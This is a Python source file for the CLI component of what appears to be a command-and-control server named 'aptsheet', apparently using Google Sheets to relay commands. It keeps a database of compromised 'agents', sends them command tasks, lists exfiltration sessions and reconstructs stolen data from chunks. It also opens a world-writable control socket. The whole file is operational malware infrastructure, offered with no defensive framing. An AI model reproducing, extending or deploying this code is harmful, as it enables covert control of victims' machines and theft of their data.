#!/usr/bin/env python3
"""
CLI Server - Unix socket server for CLI ↔ C2 Server communication
No Google Sheets API calls from CLI - all data comes from local database
"""
import socket
import json
import threading
from pathlib import Path
import os


class CLIServer:
    """Unix socket server for CLI communication"""

    def __init__(self, db, master_manager, socket_path="/tmp/aptsheet_cli.sock"):
        self.db = db
        self.master_manager = master_manager
        self.socket_path = socket_path
        self.running = False
        self.server_socket = None
        self.thread = None

    def start(self):
        """Start CLI server in background thread"""
        self.running = True
        self.thread = threading.Thread(target=self._run_server, daemon=True)
        self.thread.start()
        print("[+] CLI server started (Unix socket)")

    def stop(self):
        """Stop CLI server"""
        self.running = False
        if self.server_socket:
            try:
                self.server_socket.close()
            except:
                pass
        # Remove socket file
        try:
            if os.path.exists(self.socket_path):
                os.remove(self.socket_path)
        except:
            pass

    def _run_server(self):
        """Run Unix socket server"""
        # Remove old socket if exists
        try:
            if os.path.exists(self.socket_path):
                os.remove(self.socket_path)
        except:
            pass

        # Create Unix socket
        self.server_socket = socket.socket(socket.AF_UNIX, socket.SOCK_STREAM)
        self.server_socket.bind(self.socket_path)
        self.server_socket.listen(5)
        self.server_socket.settimeout(1.0)

        # Make socket accessible
        os.chmod(self.socket_path, 0o666)

        while self.running:
            try:
                client_socket, _ = self.server_socket.accept()
                # Handle request in separate thread
                threading.Thread(
                    target=self._handle_client,
                    args=(client_socket,),
                    daemon=True
                ).start()
            except socket.timeout:
                continue
            except Exception as e:
                if self.running:
                    print(f"[!] CLI server error: {e}")
                break

    def _handle_client(self, client_socket):
        """Handle CLI client request"""
        try:
            # Receive request
            data = b""
            while True:
                chunk = client_socket.recv(4096)
                if not chunk:
                    break
                data += chunk
                if len(chunk) < 4096:
                    break

            if not data:
                return

            request = json.loads(data.decode('utf-8'))
            command = request.get('command')

            # Dispatch command
            response = self._dispatch_command(command, request.get('params', {}))

            # Send response
            response_data = json.dumps(response).encode('utf-8')
            client_socket.sendall(response_data)

        except Exception as e:
            error_response = {
                'success': False,
                'error': str(e)
            }
            try:
                client_socket.sendall(json.dumps(error_response).encode('utf-8'))
            except:
                pass
        finally:
            try:
                client_socket.close()
            except:
                pass

    def _dispatch_command(self, command: str, params: dict) -> dict:
        """Dispatch CLI command and return response"""
        try:
            if command == 'list_agents':
                return self._cmd_list_agents()
            elif command == 'get_agent':
                return self._cmd_get_agent(params['agent_id'])
            elif command == 'get_agent_tasks':
                return self._cmd_get_agent_tasks(params['agent_id'])
            elif command == 'create_task':
                return self._cmd_create_task(params)
            elif command == 'get_task_status':
                return self._cmd_get_task_status(params['task_id'])
            elif command == 'get_stats':
                return self._cmd_get_stats()
            elif command == 'get_exfil_sessions':
                return self._cmd_get_exfil_sessions(params.get('agent_id'))
            elif command == 'get_task_result':
                return self._cmd_get_task_result(params)
            else:
                return {'success': False, 'error': f'Unknown command: {command}'}
        except Exception as e:
            return {'success': False, 'error': str(e)}

    def _cmd_list_agents(self) -> dict:
        """List all agents from database"""
        agents = self.db.get_all_agents()
        return {
            'success': True,
            'agents': agents
        }

    def _cmd_get_agent(self, agent_id: str) -> dict:
        """Get agent details"""
        agent = self.db.get_agent(agent_id)
        if not agent:
            return {'success': False, 'error': 'Agent not found'}
        return {
            'success': True,
            'agent': agent
        }

    def _cmd_get_agent_tasks(self, agent_id: str) -> dict:
        """Get agent tasks"""
        tasks = self.db.get_agent_tasks(agent_id)
        return {
            'success': True,
            'tasks': tasks
        }

    def _cmd_create_task(self, params: dict) -> dict:
        """Create task for agent (this DOES make API call to sheets)"""
        from common.utils import generate_task_id, get_timestamp
        from server.agent_session import AgentSession

        agent_id = params['agent_id']
        command = params['command']
        args = params.get('args', '')

        # Get agent from DB
        agent = self.db.get_agent(agent_id)
        if not agent:
            return {'success': False, 'error': 'Agent not found'}

        # Create session
        session = AgentSession(
            agent_id=agent['agent_id'],
            sheet_id=agent['sheet_id'],
            hostname=agent['hostname'],
            os_info=agent['os_info'],
            first_seen=agent['first_seen']
        )

        # Create task
        task_id = generate_task_id()
        timestamp = get_timestamp()

        try:
            session.create_task(task_id, command, args, timestamp)

            # Store in DB
            self.db.upsert_task({
                'Task_ID': task_id,
                'agent_id': agent['agent_id'],
                'Command': command,
                'Args': args,
                'Status': 'pending',
                'Created': timestamp,
                'Updated': timestamp,
                'Result': ''
            })

            # Increment API call counter
            self.db.increment_api_call()

            return {
                'success': True,
                'task_id': task_id,
                'timestamp': timestamp
            }
        except Exception as e:
            return {'success': False, 'error': str(e)}

    def _cmd_get_task_status(self, task_id: str) -> dict:
        """Get task status from database"""
        task = self.db.get_task(task_id)
        if not task:
            return {'success': False, 'error': 'Task not found'}
        return {
            'success': True,
            'task': task
        }

    def _cmd_get_stats(self) -> dict:
        """Get server statistics"""
        stats = self.db.get_stats()
        return {
            'success': True,
            'stats': stats
        }

    def _cmd_get_exfil_sessions(self, agent_id: str = None) -> dict:
        """Get exfiltration sessions"""
        sessions = self.db.get_exfil_sessions(agent_id)
        return {
            'success': True,
            'sessions': sessions
        }

    def _cmd_get_task_result(self, params: dict) -> dict:
        """Get and reconstruct task result from exfiltration data"""
        from server.agent_session import AgentSession
        from server.file_reconstructor import FileReconstructor

        agent_id = params['agent_id']
        session_id = params['session_id']

        # Get agent from DB
        agent = self.db.get_agent(agent_id)
        if not agent:
            return {'success': False, 'error': 'Agent not found'}

        # Create session to fetch exfil data
        session = AgentSession(
            agent_id=agent['agent_id'],
            sheet_id=agent['sheet_id'],
            hostname=agent['hostname'],
            os_info=agent['os_info'],
            first_seen=agent['first_seen']
        )

        try:
            # Get exfil data for this session
            exfil_data = session.get_exfil_data()
            session_chunks = [c for c in exfil_data if c.get('Session_ID') == session_id]

            if not session_chunks:
                return {'success': False, 'error': 'No data found for session'}

            # Reconstruct the result
            reconstructor = FileReconstructor()
            result_text = reconstructor.reconstruct_text(session_id, session_chunks)

            return {
                'success': True,
                'result': result_text
            }
        except Exception as e:
            return {'success': False, 'error': f'Failed to reconstruct result: {e}'}
